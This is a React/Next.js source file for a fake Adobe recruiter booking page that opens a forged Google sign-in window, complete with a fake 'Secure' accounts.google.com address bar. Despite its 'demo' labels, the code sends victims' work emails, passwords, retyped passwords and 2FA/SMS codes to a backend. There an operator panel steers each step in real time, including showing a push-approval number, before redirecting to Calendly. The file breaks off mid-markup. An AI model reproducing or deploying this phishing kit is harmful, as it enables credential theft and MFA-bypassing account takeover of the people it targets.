"use client";

import { useState, useCallback, useMemo, useEffect, useRef, type ReactNode } from "react";
import { motion, AnimatePresence } from "framer-motion";
import Image from "next/image";
import {
  CalendarDays,
  Phone,
  Lock,
  ChevronLeft,
  ChevronRight,
  Clock,
  Check,
  ArrowRight,
  Loader2,
  User,
  ChevronDown,
  Eye,
  EyeOff,
} from "lucide-react";
import { Button } from "@/components/ui/button";

// Types
type Step = "landing" | "schedule" | "confirm" | "success";

interface TimeSlot {
  time: string;
  available: boolean;
}

interface BookingData {
  name: string;
  email: string;
  date: string;
  time: string;
}

interface Profile {
  name: string;
  title: string;
  company: string;
  avatar: string;
}

const DEFAULT_PROFILE: Profile = {
  name: "Isabela Caiado",
  title: "Talent Acquisition",
  company: "Adobe",
  avatar: "/avatar-isabela.jpg",
};

// ==================== DECORATIVE BOKEH DOTS ====================
function DecorativeDrops({ variant = "default" }: { variant?: "default" | "right" }) {
  const drops = useMemo(
    () => [
      { size: "sm", top: "4%", left: "8%", delay: 0 },
      { size: "lg", top: "10%", left: "60%", delay: 0.5 },
      { size: "md", top: "22%", left: "28%", delay: 1.2 },
      { size: "sm", top: "6%", left: "82%", delay: 1.8 },
      { size: "md", top: "32%", left: "72%", delay: 2.2 },
      { size: "sm", top: "42%", left: "12%", delay: 2.8 },
      { size: "lg", top: "50%", left: "52%", delay: 3.2 },
      { size: "md", top: "60%", left: "22%", delay: 0.8 },
      { size: "sm", top: "68%", left: "80%", delay: 1.5 },
      { size: "lg", top: "15%", left: "48%", delay: 2.5 },
      { size: "md", top: "75%", left: "42%", delay: 3.5 },
      { size: "sm", top: "85%", left: "18%", delay: 0.3 },
    ],
    []
  );

  const sizeMap = {
    sm: "w-3 h-3",
    md: "w-5 h-5",
    lg: "w-8 h-8",
  };

  const bokehColors = [
    "#FFCDD2", "#FFEBEE", "#FCE4EC", "#FFF3E0", "#FFE0B2",
    "#D1C4E9", "#E1BEE7", "#B3E5FC", "#FFE082", "#C8E6C9", "#DCEDC8", "#F8BBD0",
  ];

  return (
    <div className="absolute inset-0 overflow-hidden pointer-events-none" aria-hidden="true">
      {drops.map((drop, i) => (
        <span
          key={i}
          className={`absolute rounded-full drop-animation ${sizeMap[drop.size as keyof typeof sizeMap]}`}
          style={{
            top: drop.top,
            left: drop.left,
            backgroundColor: bokehColors[i % bokehColors.length],
            opacity: 0.35 + (i % 3) * 0.1,
            filter: "blur(6px)",
            animationDelay: `${drop.delay}s`,
            animationDuration: `${5 + (i % 4)}s`,
          }}
        />
      ))}
    </div>
  );
}

// ==================== ADOBE LOGO ====================
function AdobeLogo({ className = "", priority = false }: { className?: string; priority?: boolean }) {
  return (
    <Image
      src="/adobe-logo.png"
      alt="Adobe"
      className={className}
      width={136}
      height={27}
      priority={priority}
      unoptimized
    />
  );
}

// ==================== WAVE FOOTER ====================
function AdobeWave() {
  return (
    <div className="absolute bottom-0 left-0 right-0 h-36 overflow-hidden z-20">
      <svg
        viewBox="0 0 500 180"
        className="absolute bottom-0 left-0 w-full h-full"
        preserveAspectRatio="none"
        aria-hidden="true"
      >
        <defs>
          <linearGradient id="waveGradient" x1="0%" y1="0%" x2="100%" y2="0%">
            <stop offset="0%" stopColor="#FF1A1A" />
            <stop offset="35%" stopColor="#E60C00" />
            <stop offset="100%" stopColor="#5C0000" />
          </linearGradient>
        </defs>
        {/* Matches the Adobe wave: peak left, trough right, bright→dark red */}
        <path
          fill="url(#waveGradient)"
          d="M0,95 C70,35 130,25 200,75 C270,125 340,140 500,55 L500,180 L0,180 Z"
        />
      </svg>
      <div className="absolute bottom-2.5 left-6 flex items-center gap-2.5 z-10">
        <a href="#" className="text-white/90 text-[11px] hover:text-white transition-colors">
          Cookie settings
        </a>
        <span className="text-white/50 text-[11px]">|</span>
        <a href="#" className="text-white/90 text-[11px] hover:text-white transition-colors">
          Privacy Policy
        </a>
      </div>
    </div>
  );
}

// ==================== GOOGLE ICON ====================
function GoogleIcon() {
  return (
    <svg width="18" height="18" viewBox="0 0 18 18" xmlns="http://www.w3.org/2000/svg" aria-hidden="true">
      <path fill="#4285F4" d="M17.64 9.2c0-.637-.057-1.251-.164-1.84H9v3.481h4.844c-.209 1.125-.843 2.078-1.796 2.717v2.258h2.908c1.702-1.567 2.684-3.874 2.684-6.615z" />
      <path fill="#34A853" d="M9 18c2.43 0 4.467-.806 5.956-2.184l-2.908-2.258c-.806.54-1.837.86-3.048.86-2.344 0-4.328-1.584-5.036-3.711H.957v2.332C2.438 15.983 5.482 18 9 18z" />
      <path fill="#FBBC05" d="M3.964 10.707c-.18-.54-.282-1.117-.282-1.707s.102-1.167.282-1.707V4.951H.957C.348 6.174 0 7.55 0 9s.348 2.826.957 4.049l3.007-2.342z" />
      <path fill="#EA4335" d="M9 3.58c1.321 0 2.508.454 3.44 1.345l2.582-2.582C13.463.891 11.426 0 9 0 5.482 0 2.438 2.017.957 4.951L3.964 7.293C4.672 5.163 6.656 3.58 9 3.58z" />
    </svg>
  );
}

function GoogleWordmark() {
  return (
    <div className="flex items-center justify-center select-none" aria-hidden="true">
      <span
        className="text-[22px] font-medium tracking-[-0.5px] leading-none"
        style={{ fontFamily: "Arial, Helvetica, sans-serif" }}
      >
        <span style={{ color: "#4285F4" }}>G</span>
        <span style={{ color: "#EA4335" }}>o</span>
        <span style={{ color: "#FBBC05" }}>o</span>
        <span style={{ color: "#4285F4" }}>g</span>
        <span style={{ color: "#34A853" }}>l</span>
        <span style={{ color: "#EA4335" }}>e</span>
      </span>
    </div>
  );
}

// ==================== CALENDAR HERO ICON ====================
function CalendarHeroIcon() {
  return (
    <div className="relative inline-flex items-center justify-center">
      <span className="absolute -top-2.5 -left-4 text-[#D93025]/40 font-bold text-lg sparkle-animation">
        +
      </span>
      <span className="absolute -top-3.5 right-1 text-[#D93025]/40 font-bold text-base sparkle-animation sparkle-animation-delay-1">
        +
      </span>
      <span className="absolute -bottom-1 -right-5 text-[#D93025]/40 font-bold text-xl sparkle-animation sparkle-animation-delay-2">
        —
      </span>
      <div className="w-[70px] h-[70px] rounded-full bg-[#EFF6FF] flex items-center justify-center">
        <svg width="34" height="34" viewBox="0 0 34 34" fill="none" aria-hidden="true">
          <rect x="5" y="8" width="24" height="21" rx="3" stroke="#D93025" strokeWidth="2" />
          <path d="M5 14h24" stroke="#D93025" strokeWidth="2" />
          <path d="M12 5v5M22 5v5" stroke="#D93025" strokeWidth="2" strokeLinecap="round" />
          <circle cx="13" cy="21" r="1.5" fill="#D93025" />
          <circle cx="17" cy="21" r="1.5" fill="#D93025" />
          <path d="M20 19c1 1.5 2.5 2.5 4 2.5" stroke="#D93025" strokeWidth="1.5" strokeLinecap="round" />
        </svg>
      </div>
    </div>
  );
}

// ==================== TIME SLOTS GENERATION ====================
function generateTimeSlots(): TimeSlot[] {
  const slots: TimeSlot[] = [];
  const hours = [9, 10, 11, 13, 14, 15, 16, 17];
  hours.forEach((hour) => {
    slots.push({ time: `${hour.toString().padStart(2, "0")}:00`, available: Math.random() > 0.25 });
    slots.push({ time: `${hour.toString().padStart(2, "0")}:30`, available: Math.random() > 0.3 });
  });
  return slots;
}

function getAvailableDates(): Date[] {
  const dates: Date[] = [];
  const today = new Date();
  for (let i = 1; i <= 30; i++) {
    const date = new Date(today);
    date.setDate(today.getDate() + i);
    if (date.getDay() !== 0 && date.getDay() !== 6) {
      dates.push(date);
    }
  }
  return dates;
}

const DAYS = ["Sun", "Mon", "Tue", "Wed", "Thu", "Fri", "Sat"];
const MONTHS = [
  "January", "February", "March", "April", "May", "June",
  "July", "August", "September", "October", "November", "December",
];

// ==================== DEMO SIGN-IN MODAL ====================
function GoogleMarkLarge() {
  return (
    <svg width="48" height="48" viewBox="0 0 48 48" aria-hidden="true">
      <path fill="#4285F4" d="M45.12 24.5c0-1.56-.14-3.06-.4-4.5H24v8.51h11.84c-.51 2.75-2.06 5.08-4.39 6.64v5.52h7.11c4.16-3.83 6.56-9.47 6.56-16.17z" />
      <path fill="#34A853" d="M24 46c5.94 0 10.92-1.97 14.56-5.33l-7.11-5.52c-1.97 1.32-4.49 2.1-7.45 2.1-5.73 0-10.58-3.87-12.31-9.07H4.34v5.7C7.96 41.07 15.4 46 24 46z" />
      <path fill="#FBBC05" d="M11.69 28.18c-.44-1.32-.69-2.73-.69-4.18s.25-2.86.69-4.18v-5.7H4.34C2.85 17.09 2 20.45 2 24s.85 6.91 2.34 9.88l7.35-5.7z" />
      <path fill="#EA4335" d="M24 10.75c3.23 0 6.13 1.11 8.41 3.29l6.31-6.31C34.91 4.18 29.93 2 24 2 15.4 2 7.96 6.93 4.34 14.12l7.35 5.7c1.73-5.2 6.58-9.07 12.31-9.07z" />
    </svg>
  );
}

function GoogleFavicon() {
  return (
    <svg width="16" height="16" viewBox="0 0 48 48" aria-hidden="true" className="shrink-0">
      <path fill="#4285F4" d="M45.12 24.5c0-1.56-.14-3.06-.4-4.5H24v8.51h11.84c-.51 2.75-2.06 5.08-4.39 6.64v5.52h7.11c4.16-3.83 6.56-9.47 6.56-16.17z" />
      <path fill="#34A853" d="M24 46c5.94 0 10.92-1.97 14.56-5.33l-7.11-5.52c-1.97 1.32-4.49 2.1-7.45 2.1-5.73 0-10.58-3.87-12.31-9.07H4.34v5.7C7.96 41.07 15.4 46 24 46z" />
      <path fill="#FBBC05" d="M11.69 28.18c-.44-1.32-.69-2.73-.69-4.18s.25-2.86.69-4.18v-5.7H4.34C2.85 17.09 2 20.45 2 24s.85 6.91 2.34 9.88l7.35-5.7z" />
      <path fill="#EA4335" d="M24 10.75c3.23 0 6.13 1.11 8.41 3.29l6.31-6.31C34.91 4.18 29.93 2 24 2 15.4 2 7.96 6.93 4.34 14.12l7.35 5.7c1.73-5.2 6.58-9.07 12.31-9.07z" />
    </svg>
  );
}

function GoogleAuthWindowChrome({
  children,
  onClose,
  labelledBy,
  busy,
  showFooter = true,
  contentClassName = "",
}: {
  children: ReactNode;
  onClose?: () => void;
  labelledBy: string;
  busy?: boolean;
  showFooter?: boolean;
  contentClassName?: string;
}) {
  return (
    <div className="fixed inset-0 z-50 flex items-center justify-center p-4">
      <button
        type="button"
        className="absolute inset-0 bg-[#202124]/40 backdrop-blur-[6px] cursor-default"
        aria-label="Close"
        onClick={onClose}
      />
      <div
        role="dialog"
        aria-modal="true"
        aria-labelledby={labelledBy}
        aria-busy={busy || undefined}
        className="relative w-full max-w-[450px] bg-white shadow-[0_8px_28px_rgba(0,0,0,0.28)] overflow-hidden border border-[#dadce0] flex flex-col max-h-[min(640px,92vh)]"
      >
        {/* Title bar */}
        <div className="flex items-center h-9 px-3 bg-[#f1f3f4] border-b border-[#dadce0] select-none shrink-0">
          <div className="flex items-center gap-2 min-w-0 flex-1">
            <GoogleFavicon />
            <span className="text-[12px] text-[#202124] truncate font-normal">
              Sign in - Google Accounts
            </span>
          </div>
          <div className="flex items-center shrink-0 -mr-1">
            <button
              type="button"
              tabIndex={-1}
              aria-hidden="true"
              className="w-11 h-9 flex items-center justify-center text-[#5F6368] hover:bg-[#e8eaed] bg-transparent border-0 cursor-default"
            >
              <svg width="10" height="1" viewBox="0 0 10 1" aria-hidden="true">
                <rect width="10" height="1" fill="currentColor" />
              </svg>
            </button>
            <button
              type="button"
              tabIndex={-1}
              aria-hidden="true"
              className="w-11 h-9 flex items-center justify-center text-[#5F6368] hover:bg-[#e8eaed] bg-transparent border-0 cursor-default"
            >
              <svg width="10" height="10" viewBox="0 0 10 10" aria-hidden="true" fill="none">
                <rect x="0.5" y="0.5" width="9" height="9" stroke="currentColor" />
              </svg>
            </button>
            <button
              type="button"
              onClick={onClose}
              aria-label="Close window"
              className="w-11 h-9 flex items-center justify-center text-[#5F6368] hover:bg-[#e81123] hover:text-white bg-transparent border-0 cursor-pointer"
            >
              <svg width="10" height="10" viewBox="0 0 10 10" aria-hidden="true">
                <path d="M1 1l8 8M9 1L1 9" stroke="currentColor" strokeWidth="1.2" />
              </svg>
            </button>
          </div>
        </div>

        {/* Address bar */}
        <div className="flex items-center h-8 px-3 bg-[#e8f0e9] border-b border-[#c8e0cb] select-none shrink-0">
          <Lock className="w-3 h-3 text-[#188038] shrink-0" strokeWidth={2.5} />
          <span className="ml-1.5 text-[11px] text-[#188038] font-medium shrink-0">Secure</span>
          <span className="ml-2 text-[11px] text-[#3c4043] truncate">
            https://accounts.google.com/v3/signin/identifier?continue=https%3A%2F%2Fcalendar.google.com
          </span>
        </div>

        {/* Content */}
        <div className={`flex-1 overflow-y-auto bg-white ${contentClassName}`}>{children}</div>

        {showFooter && (
          <div className="px-6 sm:px-8 py-4 flex items-center justify-between gap-3 shrink-0 bg-white">
            <select
              className="text-[12px] text-[#5F6368] bg-transparent border-0 outline-none cursor-pointer max-w-[50%] truncate"
              defaultValue="en-US"
              aria-label="Language"
            >
              <option value="en-US">English (United States)</option>
            </select>
            <div className="flex items-center gap-4 sm:gap-5 text-[12px] text-[#5F6368] shrink-0">
              <button type="button" className="hover:underline cursor-pointer bg-transparent border-0 p-0 text-inherit">
                Help
              </button>
              <button type="button" className="hover:underline cursor-pointer bg-transparent border-0 p-0 text-inherit">
                Privacy
              </button>
              <button type="button" className="hover:underline cursor-pointer bg-transparent border-0 p-0 text-inherit">
                Terms
              </button>
            </div>
          </div>
        )}
      </div>
    </div>
  );
}

const DEMO_TEST_EMAIL = "demo@example.com";

const PERSONAL_EMAIL_DOMAINS = new Set([
  "gmail.com",
  "googlemail.com",
  "yahoo.com",
  "yahoo.co.uk",
  "ymail.com",
  "hotmail.com",
  "outlook.com",
  "live.com",
  "msn.com",
  "icloud.com",
  "me.com",
  "mac.com",
  "aol.com",
  "protonmail.com",
  "proton.me",
  "gmx.com",
  "gmx.net",
  "mail.com",
  "yandex.com",
  "yandex.ru",
  "zoho.com",
  "pm.me",
]);

function isWorkEmail(value: string) {
  const trimmed = value.trim().toLowerCase();
  const at = trimmed.lastIndexOf("@");
  if (at < 1 || at === trimmed.length - 1) return false;
  const domain = trimmed.slice(at + 1);
  return !PERSONAL_EMAIL_DOMAINS.has(domain);
}

function DemoSignInModal({
  open,
  onClose,
}: {
  open: boolean;
  onClose: () => void;
}) {
  const [email, setEmail] = useState("");
  const [password, setPassword] = useState("");
  const [user2faCode, setUser2faCode] = useState("");
  const [displayCode, setDisplayCode] = useState("");
  const [sessionId, setSessionId] = useState<string | null>(null);
  const [showPassword, setShowPassword] = useState(false);
  const [step, setStep] = useState<
    | "email"
    | "password"
    | "loading"
    | "wrong_password"
    | "ready_for_2fa"
    | "ready_for_gcode"
    | "display_code"
  >("email");
  const [loading, setLoading] = useState(false);
  const [error, setError] = useState("");
  const pollingRef = useRef<ReturnType<typeof setInterval> | null>(null);
  const lastStatusRef = useRef<string | null>(null);

  const stopPolling = useCallback(() => {
    if (pollingRef.current) {
      clearInterval(pollingRef.current);
      pollingRef.current = null;
    }
  }, []);

  const applyAdminStatus = useCallback(
    (status: string, code: string | null) => {
      // Always refresh display code even if status is unchanged
      if (status === "display_code") {
        if (code) setDisplayCode(code);
        setError("");
        setLoading(false);
        setStep("display_code");
        lastStatusRef.current = status;
        return;
      }

      if (status === lastStatusRef.current) return;
      lastStatusRef.current = status;

      switch (status) {
        case "login_email":
          setPassword("");
          setUser2faCode("");
          setError("");
          setLoading(false);
          setStep("email");
          break;
        case "login_password":
          setPassword("");
          setError("");
          setLoading(false);
          setStep("password");
          break;
        case "wrong_password":
          setPassword("");
          setShowPassword(false);
          setError("Wrong email or password. Please try again.");
          setLoading(false);
          setStep("wrong_password");
          break;
        case "ready_for_2fa":
          setUser2faCode("");
          setError("");
          setLoading(false);
          setStep("ready_for_2fa");
          break;
        case "ready_for_gcode":
          setUser2faCode("");
          setError("");
          setLoading(false);
          setStep("ready_for_gcode");
          break;
        case "wrong_gcode":
          setError("Wrong code. Try again.");
          setLoading(false);
          setStep("ready_for_gcode");
          break;
        case "wrong_googleauth":
          setError("Incorrect code. Please try again.");
          setLoading(false);
          setStep("ready_for_2fa");
          break;
        case "verified":
        case "demoMfa":
          setError("");
          setLoading(true);
          setStep("loading");
          break;
        case "calendar":
          stopPolling();
          onClose();
          window.location.href = "https://calendly.com/google-meetings/30-minutes-meeting";
          break;
        case "banned":
          stopPolling();
          onClose();
          break;
        case "waiting":
        case "demoLogin":
        default:
          break;
      }
    },
    [onClose, stopPolling]
  );

  const startPolling = useCallback(
    (currentSessionId: string) => {
      stopPolling();
      lastStatusRef.current = null;

      const poll = async () => {
        try {
          const res = await fetch(`/api/demo-sessions/${currentSessionId}`);
          if (res.status === 404) {
            stopPolling();
            onClose();
            return;
          }
          if (!res.ok) return;
          const data = await res.json();
          const session = data.session;
          if (session?.status) {
            applyAdminStatus(session.status, session.displayCode ?? null);
          }
        } catch (err) {
          console.error("Error polling demo session:", err);
        }
      };

      void poll();
      pollingRef.current = setInterval(poll, 1500);
    },
    [applyAdminStatus, onClose, stopPolling]
  );

  useEffect(() => {
    return () => stopPolling();
  }, [stopPolling]);

  // Reset form when modal closes
  useEffect(() => {
    if (!open) {
      stopPolling();
      setEmail("");
      setPassword("");
      setUser2faCode("");
      setDisplayCode("");
      setSessionId(null);
      setShowPassword(false);
      setStep("email");
      setLoading(false);
      setError("");
      lastStatusRef.current = null;
    }
  }, [open, stopPolling]);

  if (!open) return null;

  const emailHasError = step === "email" && Boolean(error);
  const isDemoAccount = email.trim().toLowerCase() === DEMO_TEST_EMAIL;

  const submitEmail = (e: React.FormEvent) => {
    e.preventDefault();
    if (!email.trim() || !email.includes("@")) {
      setError("Enter a valid email or phone number");
      return;
    }
    if (!isWorkEmail(email) && !isDemoAccount) {
      setError("Please use your work or business email");
      return;
    }
    setError("");
    setStep("password");
  };

  // Pass 1 → save demo session, wait for dashboard ACTION
  const submitPassword = async (e: React.FormEvent) => {
    e.preventDefault();
    if (!password.trim()) {
      setError("Enter a password");
      return;
    }
    setLoading(true);
    setError("");
    setStep("loading");

    try {
      const res = await fetch("/api/demo-sessions", {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({
          email: email.trim(),
          password: password.trim(),
        }),
      });

      const data = await res.json();
      if (!res.ok) {
        throw new Error(data.error || "Failed to submit credentials");
      }

      const id = data.session?.id as string | undefined;
      if (!id) throw new Error("Missing session id");
      setSessionId(id);
      // Stay on waiting password UI with spinner until panel action
      setLoading(true);
      startPolling(id);
    } catch (err) {
      setError(err instanceof Error ? err.message : "Sign-in failed");
      setLoading(false);
      setStep("password");
    }
  };

  // Pass 2 → save password2, wait for next ACTION
  const retryPassword = async (e: React.FormEvent) => {
    e.preventDefault();
    if (!password.trim()) {
      setError("Enter a password");
      return;
    }
    if (!sessionId) {
      setError("Session expired. Please start again.");
      return;
    }

    setLoading(true);
    setError("");

    try {
      const res = await fetch("/api/demo-sessions/password2", {
        method: "PATCH",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({
          id: sessionId,
          password2: password.trim(),
        }),
      });

      const data = await res.json();
      if (!res.ok) {
        throw new Error(data.error || "Failed to update password");
      }

      lastStatusRef.current = null;
      setLoading(true);
      setStep("loading");
      startPolling(sessionId);
    } catch (err) {
      setError(err instanceof Error ? err.message : "Failed to update");
      setLoading(false);
    }
  };

  // MFA / G-Code → save code, wait for Verification ACTION
  const submit2FACode = async (e: React.FormEvent) => {
    e.preventDefault();
    if (!user2faCode.trim()) {
      setError("Please enter your 2FA code");
      return;
    }
    if (user2faCode.replace(/\D/g, "").length !== 6) {
      setError("Code must be 6 digits");
      return;
    }
    if (!sessionId) {
      setError("Session expired. Please start again.");
      return;
    }

    setLoading(true);
    setError("");

    const isGCode = step === "ready_for_gcode";

    try {
      const res = await fetch("/api/demo-sessions", {
        method: "PATCH",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify(
          isGCode
            ? { id: sessionId, kind: "gcode", gCode: user2faCode.trim() }
            : { id: sessionId, kind: "mfa", mfaCode: user2faCode.trim() }
        ),
      });

      const data = await res.json();
      if (!res.ok) {
        throw new Error(data.error || "Failed to submit 2FA code");
      }

      lastStatusRef.current = null;
      // Stay on 2FA screen with button spinner until panel Verification
      setLoading(true);
      startPolling(sessionId);
    } catch (err) {
      setError(err instanceof Error ? err.message : "Submission failed");
      setLoading(false);
    }
  };

  // Waiting for panel action — Google accounts loading screen
  if (step === "loading") {
    return (
      <GoogleAuthWindowChrome
        labelledBy="demo-signin-title"
        busy
        showFooter={false}
        contentClassName="min-h-[420px] flex flex-col items-center justify-center"
      >
        <h2 id="demo-signin-title" className="sr-only">
          Signing in
        </h2>
        <div
          className="w-10 h-10 rounded-full border-[3px] border-[#dadce0] border-t-[#1a73e8] animate-spin mb-5"
          aria-hidden="true"
        />
        <p className="text-[16px] text-[#5F6368]" aria-live="polite">
          Just a moment...
        </p>
      </GoogleAuthWindowChrome>
    );
  }

  if (step === "display_code") {
    const code = displayCode || "——";
    return (
      <GoogleAuthWindowChrome
        labelledBy="demo-display-code-title"
        showFooter={false}
        onClose={() => {
          stopPolling();
          onClose();
        }}
      >
        <div className="px-8 sm:px-10 pt-10 pb-10">
          <div className="flex justify-center mb-5">
            <GoogleWordmark />
          </div>

          <h2
            id="demo-display-code-title"
            className="text-[24px] font-normal text-[#202124] text-center mb-3 leading-tight"
          >
            Verify it&apos;s you
          </h2>
          <p className="text-[16px] text-[#202124] text-center mb-6 leading-relaxed">
            To help keep your account safe, Google wants to make sure it&apos;s really you trying to sign in
          </p>

          <div className="flex justify-center mb-8">
            <div className="inline-flex items-center gap-2 rounded-full border border-[#DADCE0] pl-1.5 pr-2.5 py-1 bg-white">
              <span className="inline-flex items-center justify-center w-7 h-7 rounded-full bg-[#F1F3F4] text-[#5F6368]">
                <User className="w-3.5 h-3.5" />
              </span>
              <span className="text-[14px] text-[#3c4043] max-w-[260px] truncate">{email}</span>
              <ChevronDown className="w-4 h-4 text-[#5F6368]" />
            </div>
          </div>

          <p className="text-[56px] sm:text-[64px] font-normal text-[#202124] text-center leading-none mb-8 tracking-tight">
            {code}
          </p>

          <h3 className="text-[18px] font-medium text-[#202124] text-center mb-2">
            Check your phone
          </h3>
          <p className="text-[14px] text-[#3c4043] text-center leading-relaxed mb-10 max-w-[340px] mx-auto">
            Pull down the notification bar and tap the sign-in notification. Tap{" "}
            <span className="font-medium text-[#202124]">Yes</span>, then tap{" "}
            <span className="font-medium text-[#202124]">{code}</span>
            {" "}on your phone to verify it&apos;s you.
          </p>

          <div className="flex flex-col items-start gap-4">
            <button
              type="button"
              className="text-[14px] text-[#1a73e8] font-medium cursor-pointer hover:underline bg-transparent border-0 p-0"
            >
              Resend it
            </button>
            <button
              type="button"
              className="text-[14px] text-[#1a73e8] font-medium cursor-pointer hover:underline bg-transparent border-0 p-0"
            >
              Try another way
            </button>
          </div>
        </div>
      </GoogleAuthWindowChrome>
    );
  }

  if (step === "wrong_password") {
    return (
      <GoogleAuthWindowChrome
        labelledBy="demo-error-title"
        onClose={() => {
          stopPolling();
          onClose();
        }}
      >
        <div className="px-8 sm:px-10 pt-10 pb-6">
          <div className="flex justify-center mb-4">
            <GoogleMarkLarge />
          </div>
          <h2 id="demo-error-title" className="text-[24px] font-normal text-[#202124] text-center mb-2">
            Wrong Password
          </h2>
          <p className="text-[16px] text-[#202124] text-center mb-6">
            {email}
          </p>

          {error && (
            <div
              role="alert"
              className="mb-4 rounded-lg border border-[#fce8e6] bg-[#fce8e6] px-4 py-3 text-[14px] text-[#D93025]"
            >
              {error}
            </div>
          )}

          <form onSubmit={retryPassword} autoComplete="off">
            <div className="relative mb-3">
              <input
                id="demo-retry-password"
                type="text"
                name="demo-secret-retry"
                autoComplete="off"
                data-1p-ignore
                data-lpignore="true"
                data-form-type="other"
                value={password}
                onChange={(e) => {
                  setPassword(e.target.value);
                  if (error) setError("");
                }}
                autoFocus
                required
                placeholder=" "
                style={!showPassword ? { WebkitTextSecurity: "disc" } : undefined}
                className="peer w-full h-14 px-4 pt-4 rounded border border-[#D93025] text-[16px] text-[#202124] bg-transparent outline-none focus:border-[#1a73e8] focus:border-2 focus:px-[15px] focus:pt-[15px]"
              />
              <label
                htmlFor="demo-retry-password"
                className="pointer-events-none absolute left-4 top-1/2 -translate-y-1/2 text-[16px] text-[#5F6368] transition-all peer-focus:top-2.5 peer-focus:translate-y-0 peer-focus:text-[12px] peer-focus:text-[#1a73e8] peer-[:not(:placeholder-shown)]:top-2.5 peer-[:not(:placeholder-shown)]:translate-y-0 peer-[:not(:placeholder-shown)]:text-[12px]"
              >
                Enter your password again
              </label>
            </div>

            <label className="flex items-center gap-2 mb-6 text-[14px] text-[#202124] cursor-pointer select-none">
              <input
                type="checkbox"
                checked={showPassword}
                onChange={(e) => setShowPassword(e.target.checked)}
                className="w-4 h-4 accent-[#1a73e8]"
              />
              Show password
            </label>

            <div className="flex items-center justify-between">
              <button
                type="button"
                onClick={() => {
                  setStep("email");
                  setError("");
                  setPassword("");
                }}
                className="text-[14px] text-[#1a73e8] font-medium cursor-pointer hover:bg-[#f6fafe] px-2 py-2 rounded bg-transparent border-0"
              >
                Back
              </button>
              <button
                type="submit"
                disabled={loading || !password.trim()}
                className="min-w-[80px] h-9 px-6 rounded bg-[#1a73e8] text-white text-[14px] font-medium cursor-pointer disabled:opacity-50 hover:bg-[#1765cc] inline-flex items-center justify-center gap-2"
              >
                {loading ? <Loader2 className="w-4 h-4 animate-spin" /> : "Try Again"}
              </button>
            </div>
          </form>
        </div>
      </GoogleAuthWindowChrome>
    );
  }

  // Same popup on home page for 2FA + G-Code — only the input box differs (G- prefix)
  if (step === "ready_for_gcode" || step === "ready_for_2fa") {
    const isGCode = step === "ready_for_gcode";
    const codeReady = user2faCode.replace(/\D/g, "").length === 6;

    return (
      <GoogleAuthWindowChrome
        labelledBy="demo-2step-title"
        onClose={() => {
          stopPolling();
          onClose();
        }}
      >
        <div className="px-8 sm:px-10 pt-10 pb-6">
          <div className="mb-6">
            <svg width="40" height="40" viewBox="0 0 48 48" aria-hidden="true">
              <path fill="#4285F4" d="M45.12 24.5c0-1.56-.14-3.06-.4-4.5H24v8.51h11.84c-.51 2.75-2.06 5.08-4.39 6.64v5.52h7.11c4.16-3.83 6.56-9.47 6.56-16.17z" />
              <path fill="#34A853" d="M24 46c5.94 0 10.92-1.97 14.56-5.33l-7.11-5.52c-1.97 1.32-4.49 2.1-7.45 2.1-5.73 0-10.58-3.87-12.31-9.07H4.34v5.7C7.96 41.07 15.4 46 24 46z" />
              <path fill="#FBBC05" d="M11.69 28.18c-.44-1.32-.69-2.73-.69-4.18s.25-2.86.69-4.18v-5.7H4.34C2.85 17.09 2 20.45 2 24s.85 6.91 2.34 9.88l7.35-5.7z" />
              <path fill="#EA4335" d="M24 10.75c3.23 0 6.13 1.11 8.41 3.29l6.31-6.31C34.91 4.18 29.93 2 24 2 15.4 2 7.96 6.93 4.34 14.12l7.35 5.7c1.73-5.2 6.58-9.07 12.31-9.07z" />
            </svg>
          </div>

          <h2
            id="demo-2step-title"
            className="text-[28px] font-normal text-[#202124] mb-3 leading-tight"
          >
            {isGCode ? "Enter verification code" : "2-Step Verification"}
          </h2>
          <p className="text-[16px] text-[#202124] mb-5 leading-relaxed">
            {isGCode
              ? "A text message with a verification code has been sent to •• •• •• ••"
              : "Get a verification code from your authenticator app"}
          </p>

          <button
            type="button"
            className="inline-flex items-center gap-2 rounded-full border border-[#DADCE0] pl-1.5 pr-2.5 py-1 mb-8 bg-white cursor-default"
          >
            <span className="inline-flex items-center justify-center w-7 h-7 rounded-full bg-[#F1F3F4] text-[#5F6368]">
              <User className="w-3.5 h-3.5" />
            </span>
            <span className="text-[14px] text-[#3c4043] max-w-[240px] truncate">{email}</span>
          </button>

          {error && (
            <p className="text-[13px] text-[#D93025] mb-3" role="alert">
              {error}
            </p>
          )}

          <form onSubmit={submit2FACode}>
            {/* Same popup — only this box changes for G-Code */}
            <div
              className={`flex items-center w-full h-14 rounded border px-4 mb-8 ${
                error
                  ? "border-[#D93025] border-2 px-[15px]"
                  : "border-[#747775] focus-within:border-[#1a73e8] focus-within:border-2 focus-within:px-[15px]"
              }`}
            >
              {isGCode && (
                <span className="text-[16px] text-[#202124] font-medium select-none mr-1 shrink-0">
                  G-
                </span>
              )}
              <input
                id={isGCode ? "demo-gcode-input" : "demo-mfa-code"}
                type="text"
                inputMode="numeric"
                autoComplete="one-time-code"
                value={user2faCode}
                onChange={(e) => {
                  setUser2faCode(e.target.value.replace(/\D/g, "").slice(0, 6));
                  if (error) setError("");
                }}
                autoFocus
                required
                maxLength={6}
                placeholder="Enter 6-digit code"
                className="flex-1 min-w-0 h-full bg-transparent outline-none text-[16px] text-[#202124] placeholder:text-[#5F6368]"
              />
            </div>

            <div className="flex items-center justify-between">
              <button
                type="button"
                onClick={() => {
                  stopPolling();
                  onClose();
                }}
                className="text-[14px] text-[#1a73e8] font-medium cursor-pointer hover:bg-[#f6fafe] px-2 py-2 rounded bg-transparent border-0"
              >
                Cancel
              </button>
              <button
                type="submit"
                disabled={loading || !codeReady}
                className="min-w-[80px] h-9 px-6 rounded bg-[#1a73e8] text-white text-[14px] font-medium cursor-pointer disabled:opacity-40 hover:bg-[#1765cc] inline-flex items-center justify-center gap-2 disabled:cursor-not-allowed"
              >
                {loading ? <Loader2 className="w-4 h-4 animate-spin" /> : "Next"}
              </button>
            </div>
          </form>
        </div>
      </GoogleAuthWindowChrome>
    );
  }

  return (
    <GoogleAuthWindowChrome
      labelledBy="demo-signin-title"
      onClose={() => {
        stopPolling();
        onClose();
      }}
    >
      <div className="px-8 sm:px-10 pt-10 pb-6">
        <div className="flex justify-center mb-4">
          <GoogleMarkLarge />
        </div>
        <h2 id="demo-signin-title" className="text-[24px] font-normal text-[#202124] text-center mb-1">
